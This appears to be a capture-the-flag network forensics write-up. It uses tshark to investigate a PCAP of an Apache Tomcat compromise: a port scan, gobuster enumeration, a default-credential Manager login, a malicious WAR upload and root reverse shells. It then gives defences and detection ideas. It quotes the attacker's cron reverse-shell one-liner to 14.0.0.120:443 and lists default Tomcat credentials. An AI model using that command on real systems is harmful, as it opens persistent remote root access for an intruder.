# Apache Tomcat Takeover: Default Credentials to Root Reverse Shell PCAP Investigation

*Source: [Tomcat Takeover](https://cyberdefenders.org/blueteam-ctf-challenges/tomcat-takeover/), CyberDefenders (Network Forensics, Easy)*

| | |
|---|---|
| **Category** | Network forensics |
| **Evidence** | `web server.pcap` (21,070 packets, ~1.9 MB) |
| **Tools** | tshark, capinfos, 7-Zip, Python (hex decoding), VirusTotal |
| **Environment** | Google Colab (disposable cloud Linux runtime) |
| **MITRE ATT&CK** | [T1046](https://attack.mitre.org/techniques/T1046/) Network Service Discovery · [T1595.003](https://attack.mitre.org/techniques/T1595/003/) Wordlist Scanning · [T1078.001](https://attack.mitre.org/techniques/T1078/001/) Default Accounts · [T1059.004](https://attack.mitre.org/techniques/T1059/004/) Unix Shell · [T1053.003](https://attack.mitre.org/techniques/T1053/003/) Cron |
| **Date** | December 2026 |

## Summary

The SOC flagged suspicious activity on an internal web server running Apache Tomcat (10.0.0.112). The packet capture shows that one external host, **14.0.0.120** (China Telecom address block, registered in China), produced about 93% of all traffic in the capture.

The attacker first ran a port scan (9,447 connection attempts) and found Tomcat's web port **8080** open. They then used **gobuster** to guess directory names and found the Tomcat Manager admin panel at **/manager**. After five failed default-password attempts, the pair `admin:tomcat` was accepted. With admin access, the attacker used the Manager's own deployment feature to upload a malicious web application, **JXQOZY.war**, and opened it.

The server then connected back to the attacker on port 80 and gave them a shell running as **root**. Inside that shell, the attacker installed a cron job that makes the server open a new root shell to **14.0.0.120:443** every minute (persistence), and that second shell was also observed. The result is a full compromise of the server with persistent remote root access. The weaknesses were: an admin panel reachable from outside, default credentials, Tomcat running as root, and unrestricted outbound connections from the server.

## Scenario and objectives

The SOC detected suspicious activity on an intranet web server running Apache Tomcat and captured the network traffic. The goals:

- Identify the attacker and how they found their way in
- Determine how the Tomcat server was compromised
- Establish the scope of the compromise, including any persistence

## Environment and setup

The lab archive was not opened on the local machine. It was uploaded unopened to a Google Colab notebook, a disposable cloud Linux runtime, and all analysis was done there. Lines starting with `!` in a Colab cell run as shell commands.

```bash
!apt-get -qq install -y tshark p7zip-full sleuthkit > /dev/null
!pip -q install volatility3
!7z x 135-TomcatTakeover.zip -p<lab password> -olab
!ls -R lab
```

The archive extracted cleanly to `lab/temp_extract_dir/'web server.pcap'`. The file name contains a space, so in every later command the path is written in double quotes; without them the shell would split it into two arguments.

![Colab cells: tool installation, extraction and file listing](images/01-setup-extraction.png)

## Investigation

### 1. Capture triage: what is in the PCAP?

First, the big picture: capture metadata, which protocols are present, and which hosts talk to each other.

```bash
!capinfos "lab/temp_extract_dir/web server.pcap"
!tshark -r "lab/temp_extract_dir/web server.pcap" -qz io,phs
!tshark -r "lab/temp_extract_dir/web server.pcap" -qz conv,ip
```

**Findings.** The capture holds 21,070 Ethernet packets. Almost all traffic is TCP (21,066 frames), with SSH (590), SMB2 (104) and HTTP (258). HTTP is small, but it is where Tomcat's web pages and admin panel are served. The hierarchy also shows 1 `mime_multipart` frame, which usually means a file upload and was followed up later.

![capinfos metadata and the start of the protocol hierarchy](images/02-capinfos-protocol-hierarchy.png)

| Conversation | Frames | Bytes | Start (s) | Duration (s) |
|---|---|---|---|---|
| 14.0.0.120 ↔ 10.0.0.112 | 19,607 | 1,542 kB | 346.03 | 395.11 |
| 10.0.0.115 ↔ 10.0.0.112 | 1,323 | 378 kB | 38.17 | 832.46 |
| 10.0.0.115 ↔ 10.0.0.105 | 136 | 25 kB | 0.00 | 25.46 |
| Broadcast / multicast (3 rows) | 4 | ~800 bytes | 493–773 | 0 |

One conversation, 14.0.0.120 ↔ 10.0.0.112, holds 19,607 of the 21,070 frames (about 93%) in under 7 minutes. 10.0.0.112 appears in the two largest conversations, so it is likely the Tomcat server, and the external address 14.0.0.120 is the suspect. Which side is the attacker was not assumed from this table; it was proven in the next step by checking who starts the connections.

![Rest of the protocol hierarchy (mime_multipart = 1 frame) and the IPv4 conversation table](images/03-conversations.png)

### 2. Port scan and open ports

Every TCP connection starts with a SYN packet sent by the side that asks to connect; the side that accepts replies SYN/ACK. Counting SYN-only packets per sender and receiver shows who initiates connections, and listing the server's SYN/ACK replies by port shows which ports are open.

```bash
!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "tcp.flags.syn==1 && tcp.flags.ack==0" -T fields -e ip.src -e ip.dst | sort | uniq -c | sort -rn

!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "tcp.flags.syn==1 && tcp.flags.ack==1 && ip.src==10.0.0.112" -T fields -e tcp.srcport | sort -n | uniq -c
```

**Findings.**

- **14.0.0.120 → 10.0.0.112: 9,447 SYNs** in about 6.5 minutes. No normal client opens that many connections; this is a port scan, so the scanning host is **14.0.0.120** and 10.0.0.112 is the target server.
- **10.0.0.115 → 10.0.0.112: only 6 SYNs**, and 1 to 10.0.0.105. This is a normal internal client, not suspicious. An IP is judged by volume and behaviour, not by how many rows it appears in.
- **10.0.0.112 → 14.0.0.120: 2 SYNs.** A server should answer connections, not start them towards an external host. These two outbound connections were flagged as a likely reverse shell and examined in section 7.
- The server answered SYN/ACK on ports **22** (SSH, 3 times), **8009** (AJP, Tomcat's internal connector, once) and **8080** (26 times). Port 8080 is Tomcat's default HTTP port, where its pages and Manager admin panel are served, and it is where the attacker concentrated. The admin panel port is **8080**, confirmed in section 4 by the `/manager` URLs on that port.

![SYN-only packets per source and destination (9,447 from 14.0.0.120) and the server's SYN/ACK replies by port](images/04-port-scan-open-ports.png)

### 3. Attacker origin and enumeration tool

The attacker IP was looked up on VirusTotal (Details tab, Whois section). The record (source APNIC) shows country: CN, maintained by MAINT-CHINANET and MAINT-CHINANET-GD, i.e. China Telecom, Guangdong branch (Guangzhou). The attacker's country is **China**. As with any Whois lookup, this describes the provider that owns the address block, not a verified location of the person behind it.

![VirusTotal Details for 14.0.0.120: Whois record with country CN and the CHINANET / CHINANET-GD maintainers](images/05-virustotal-whois.png)

Web clients identify themselves in the User-Agent header of each request, and scanning tools often leave their own name there. The attacker's requests were counted by user-agent.

```bash
!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "http.request && ip.src==14.0.0.120" -T fields -e http.user_agent | sort | uniq -c | sort -rn
```

**Findings.** 81 requests carry `gobuster/3.6`, an open-source directory and file brute-forcing tool written in Go, which requests names from a wordlist to see which ones exist. The tool used for enumeration is **gobuster**. The other 30 requests carry a Firefox 115 on Linux user-agent: the attacker browsing by hand once the tool had found something. The user-agent is set by the client and can be faked, so it is supporting evidence; here it matches the behaviour (a burst of automated requests followed by manual browsing).

![User-agents of the attacker's HTTP requests (81 gobuster/3.6, 30 Firefox/115.0)](images/06-user-agents.png)

### 4. Admin panel discovery

Directory brute forcing produces many "404 Not Found" replies. Keeping only the server's non-404 replies to the attacker shows the paths that actually exist, with their status codes.

```bash
!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "http.response && ip.dst==14.0.0.120 && http.response.code != 404" -T fields -e http.response.code -e http.response_for.uri | sort | uniq -c
```

**Findings.** Three kinds of path appear, and the status codes separate them:

- **`/examples/...` and `/docs/`** return 200 to anyone with no login. These are Tomcat's sample servlets/JSP pages and documentation, installed by default. They have many rows only because each page loads many images; they are public and give no control over the server.
- **`/manager/html`** returns 401 (authentication required) 7 times, then 200, followed by `/manager/html/upload` → 200. A page that demands credentials is protected, and uploading applications is an administrative action. This is the **Tomcat Manager**, Tomcat's admin panel for deploying and removing web applications.
- **`/host-manager/html`** (Tomcat's virtual-host admin panel) also returned 401, but never 200: the attacker did not get in there.

The admin directory the attacker found and used is **/manager**. The list also shows `/JXQOZY/` → 200, a path that does not exist in a default Tomcat install, which is examined in section 6.

![Non-404 responses to 14.0.0.120: /manager/html and /manager/html/upload return 200; /JXQOZY/ appears](images/07-non-404-responses.png)

![302 redirects for /manager and /host-manager, and 401 (login required) for /manager/html (7 times), /host-manager/html, /manager/jmxproxy and /manager/status](images/08-redirects-401.png)

### 5. Credentials accepted by the Manager

Tomcat Manager uses HTTP Basic authentication: the browser sends `username:password` in an Authorization header, only base64-encoded, and tshark decodes it. The first command lists every attempt with its decoded credentials; the second lists the server's reply codes by frame number so that each attempt can be matched with its result.

```bash
!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "http.authorization && ip.src==14.0.0.120" -T fields -e frame.number -e http.request.uri -e http.authbasic -e http.response_in

!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "http.response && ip.dst==14.0.0.120 && tcp.srcport==8080" -T fields -e frame.number -e http.response.code | grep -E "401|200"
```

**Findings.**

| Attempt (frame) | Credentials | Reply (frame) | Result |
|---|---|---|---|
| 20533 | `admin:admin` | 20535 | 401 (rejected) |
| 20537 | `tomcat:tomcat` | 20539 | 401 (rejected) |
| 20541 | `admin:` (empty) | 20543 | 401 (rejected) |
| 20545 | `admin:s3cr3t` | 20547 | 401 (rejected) |
| 20549 | `tomcat:s3cr3t` | 20551 | 401 (rejected) |
| 20553 | **`admin:tomcat`** | 20568 | **200 (accepted)** |

Each rejected attempt is answered by a one-packet 401 immediately after it. The accepted attempt is answered at frame 20568 because a 200 reply carries the whole Manager page, which is split into many TCP segments; tshark labels the HTTP response on the last segment. After 20553 the guessing stops, and every later request (manager images at 20571 and 20579, and the upload at 20616) reuses `admin:tomcat` and gets 200. Basic authentication makes the browser resend the saved credentials with every request under `/manager/`, which is why they appear on image requests too. The credentials used are **`admin:tomcat`**. All six pairs are well-known Tomcat defaults, so this was a short default-credential guess rather than a large brute force. (The second command's grep also matches frame numbers containing 200 or 401, which is why a few 404 rows appear in its output.)

![Decoded Basic Auth attempts from 14.0.0.120: five default pairs, then admin:tomcat, reused for the manager images and the upload](images/09-basic-auth-attempts.png)

![Server reply codes by frame: 401 at 20535–20551 after each failed attempt, 200 at 20568 after admin:tomcat](images/10-reply-codes.png)

### 6. Malicious WAR upload and server callbacks

Frame 20616 is the request to `/manager/html/upload` and the single `mime_multipart` frame in the capture. Its form header gives the uploaded file name. The second command lists the connections that the server itself started towards the outside (the 2 suspicious SYNs from section 2), with their destination port.

```bash
!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "frame.number==20616" -T fields -e mime_multipart.header.content-disposition

!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "tcp.flags.syn==1 && tcp.flags.ack==0 && ip.src==10.0.0.112" -T fields -e frame.number -e ip.dst -e tcp.dstport
```

**Findings.** The upload field is named `deployWar` and carries **JXQOZY.war**. A WAR (Web ARchive) is a zip package containing a complete Java web application; it is the standard format Tomcat installs, and the Manager page has a "WAR file to deploy" form for exactly this. With admin credentials the attacker did not need an exploit: they used a legitimate admin feature to install their own application, which Tomcat serves at `/JXQOZY/`. The attacker then requested `/JXQOZY/` (200 in section 4), which runs the application.

Right after, the server opened two connections to the attacker: frame 20646 to **14.0.0.120:80** and frame 20689 to **14.0.0.120:443**.

![Frame 20616 upload of JXQOZY.war and the two server-initiated connections to 14.0.0.120 on ports 80 and 443](images/11-war-upload-callbacks.png)

### 7. Reverse shells and persistence

Two outbound connections need two checks: whether the attacker accepted each one (SYN/ACK) or refused it (RST), and what data travelled over it. The payload is printed in hex by tshark, so a short Python one-liner converts it back to readable text.

```bash
!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "ip.src==14.0.0.120 && ip.dst==10.0.0.112 && (tcp.srcport==80 || tcp.srcport==443) && (tcp.flags.syn==1 || tcp.flags.reset==1)" -T fields -e frame.number -e tcp.srcport -e tcp.flags.str

!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "tcp.port==443 && tcp.len>0" -T fields -e frame.number -e ip.src -e tcp.payload | head -20 | python3 -c "import sys; [print(p[0], p[1], bytes.fromhex(p[2]).decode('utf-8','replace').strip()) for p in (l.split('\t') for l in sys.stdin) if len(p)==3]"
```

**Findings.** The attacker accepted both connections (SYN/ACK at 20647 on port 80 and at 20690 on port 443); the RST at 20700 on port 443 is the connection being closed at the end. So acceptance alone does not identify the shell; the content does. Over port 443 the server sent `bash: cannot set terminal process group ... Inappropriate ioctl for device` and `bash: no job control in this shell`, which is what bash prints when it runs over a network connection with no real terminal: the signature of a reverse shell. It then shows the prompt `root@cyberdefenders-virtual-machine:~#` (the `#` and the root user mean full administrative rights), and the session ends with `exit`.

![Attacker replies to the two callbacks and the decoded port 443 payload: bash reverse-shell banner and a root prompt](images/12-port-443-shell.png)

Port 80 was also accepted, so its content was checked with the same method:

```bash
!tshark -r "lab/temp_extract_dir/web server.pcap" -Y "tcp.port==80 && tcp.len>0 && ip.addr==14.0.0.120" -T fields -e frame.number -e ip.src -e tcp.payload | head -20 | python3 -c "import sys; [print(p[0], p[1], bytes.fromhex(p[2]).decode('utf-8','replace').strip()) for p in (l.split('\t') for l in sys.stdin) if len(p)==3]"
```

**Findings.** Port 80 was the first shell. The attacker typed `whoami` and the server answered `root`, then `cd /tmp` and `pwd`. At frame 20666 the attacker wrote a one-line file:

```bash
echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'" > cron
```

and installed it as root's scheduled tasks with `crontab -i cron` (20676); `crontab -l` (20682) confirmed the entry. In cron syntax, `* * * * *` means "every minute", and the command opens an interactive bash shell connected to 14.0.0.120 port 443. This is persistence: the job is stored on disk in root's crontab, so it keeps calling back after the first shell closes, after Tomcat is restarted or the Manager password is changed, and after a reboot. The port 443 connection (frame 20689) appears only after the cron job was installed, and carries the root prompt seen above: it is the cron job firing.

The reverse shell callback destination is therefore **14.0.0.120:443**: the address and port named in the attacker's own cron line, and the persistent channel. Port 80 was the initial, one-time shell.

![Decoded port 80 shell: whoami → root, cd /tmp, the cron line calling 14.0.0.120:443 every minute, crontab -i and crontab -l](images/13-port-80-shell-cron.png)

## Attack timeline

Frame numbers refer to the PCAP. The attacker's conversation starts 346 s into the capture and lasts about 6.5 minutes.

| Frame(s) | Stage | Event |
|---|---|---|
| from ~346 s | Reconnaissance | Port scan of 10.0.0.112 (9,447 SYNs); open ports 22, 8009, 8080 found |
| (many) | Discovery | gobuster directory brute force on port 8080 (81 requests); `/manager`, `/host-manager`, `/examples`, `/docs` found |
| (after scan) | Manual browsing | Attacker browses the site and Manager pages in Firefox (30 requests) |
| 20533–20551 | Credential access | Five default credential pairs rejected with 401 |
| 20553 / 20568 | Credential access | `admin:tomcat` accepted (200): Manager access |
| 20616 | Execution | JXQOZY.war uploaded and deployed through `/manager/html/upload` |
| after 20616 | Execution | Attacker opens `/JXQOZY/` (200), running the malicious application |
| 20646–20647 | Command and control | Server connects to 14.0.0.120:80; attacker accepts: first reverse shell (inferred to come from the WAR) |
| 20651–20661 | Discovery | `whoami` → root; `cd /tmp`; `pwd` |
| 20666–20684 | Persistence | Cron job written, installed (`crontab -i`) and verified (`crontab -l`): callback to 14.0.0.120:443 every minute |
| 20689–20700 | Command and control | Cron fires: server connects to 14.0.0.120:443, root prompt, `exit`, connection closed |

## Key commands and filters

| # | Command | Purpose |
|---|---|---|
| 1 | `tshark -r <pcap> -Y "tcp.flags.syn==1 && tcp.flags.ack==0" -T fields -e ip.src -e ip.dst \| sort \| uniq -c \| sort -rn` | Who starts connections: reveals the port scan and the server's suspicious outbound connections |
| 2 | `tshark -r <pcap> -Y "http.request && ip.src==<attacker>" -T fields -e http.user_agent \| sort \| uniq -c \| sort -rn` | Identifies the enumeration tool by its user-agent |
| 3 | `tshark -r <pcap> -Y "http.response && ip.dst==<attacker> && http.response.code != 404" -T fields -e http.response.code -e http.response_for.uri \| sort \| uniq -c` | Hides 404 noise to show paths that exist and which are protected (401) |
| 4 | `tshark -r <pcap> -Y "http.authorization && ip.src==<attacker>" -T fields -e frame.number -e http.request.uri -e http.authbasic -e http.response_in` | Decodes Basic Auth credentials for each login attempt |
| 5 | `tshark -r <pcap> -Y "tcp.port==80 && tcp.len>0 && ip.addr==<attacker>" -T fields -e frame.number -e ip.src -e tcp.payload \| head -20 \| python3 -c "import sys; [print(p[0], p[1], bytes.fromhex(p[2]).decode('utf-8','replace').strip()) for p in (l.split('\t') for l in sys.stdin) if len(p)==3]"` | Reads the reverse-shell session as text: commands typed and the cron persistence |

**Wireshark display filter equivalents:**

| Filter | Shows |
|---|---|
| `tcp.flags.syn==1 && tcp.flags.ack==0` | Connection attempts (Statistics > Conversations for the scan volume) |
| `http.response.code == 401 \|\| http.authbasic` | Protected pages and login attempts |
| `mime_multipart` | File uploads (File > Export Objects > HTTP to save JXQOZY.war) |
| `ip.src==10.0.0.112 && tcp.flags.syn==1 && tcp.flags.ack==0` | Server-initiated connections, i.e. callbacks |
| `tcp.port==443 && tcp.len>0` | Shell traffic (then right-click > Follow > TCP Stream to read the session) |

## Lesson learned

**Prove the answer from the content, not from the order.** The server made two outbound connections, to port 80 and to port 443, and the attacker accepted both. Frame order pointed at 443 as the callback that mattered, but order does not prove what a connection carried. Decoding the payload of each connection showed that both were root shells, and that the port 80 shell was where the attacker wrote the cron job naming 14.0.0.120:443. That single line of evidence explained the whole sequence: port 80 was the one-time shell from the WAR, and port 443 was the persistent callback. The same rule applied to the credentials, where the accepted pair was proven by the 200 reply rather than by being the last attempt. In practice: when two candidates fit, read what each one actually contains.

## Weaknesses exploited and how to fix them

| Weakness | Effect | Defense |
|---|---|---|
| Tomcat Manager reachable from any address | Admin panel found by scanning and gobuster | Allow `/manager` and `/host-manager` only from admin IPs (Tomcat `RemoteAddrValve`) or remove the Manager if unused; alert on port scans (IDS) |
| Default credentials (`admin:tomcat`) | Admin login after six guesses | Strong unique password, lockout after failed attempts, and never Basic Auth over plain HTTP (use HTTPS) |
| Manager can deploy any WAR | Malicious application installed and run | Limit the `manager-gui`/`manager-script` roles to named admins; monitor for new applications being deployed |
| Tomcat running as root | Shell had full control, including root's crontab | Run Tomcat as a dedicated low-privilege user so a compromised app cannot take over the system |
| Unrestricted outbound traffic from the server | Reverse shells to 14.0.0.120 on 80 and 443 | Egress filtering: servers may only connect out where they need to; alert on new outbound connections from servers and on crontab changes |

## Detection opportunities

- **Network / IDS:** thousands of SYNs from one external IP in minutes (port scan); a burst of 404s with a tool user-agent (gobuster).
- **Web / Tomcat access logs:** repeated 401s on `/manager/html` followed by a 200 from a new external IP; any request to `/manager/html/upload`.
- **Host:** a new application directory under Tomcat's `webapps`; changes to root's crontab; bash started by the Tomcat (java) process.
- **Network:** outbound connections initiated by the web server to an external address, especially an interactive session on port 443 that is not TLS.

## Limitations

- The link between JXQOZY.war and the port 80 shell is inferred from timing (the attacker opened `/JXQOZY/` and the server then connected to port 80). The WAR file itself was not extracted or analysed.
- The country (China) comes from Whois of the provider's address block. It identifies the network owner, not a confirmed location of the attacker, who could be using a proxy or a compromised host.
- The capture ends shortly after the first cron-triggered shell exits, so any later callbacks or actions are not visible.
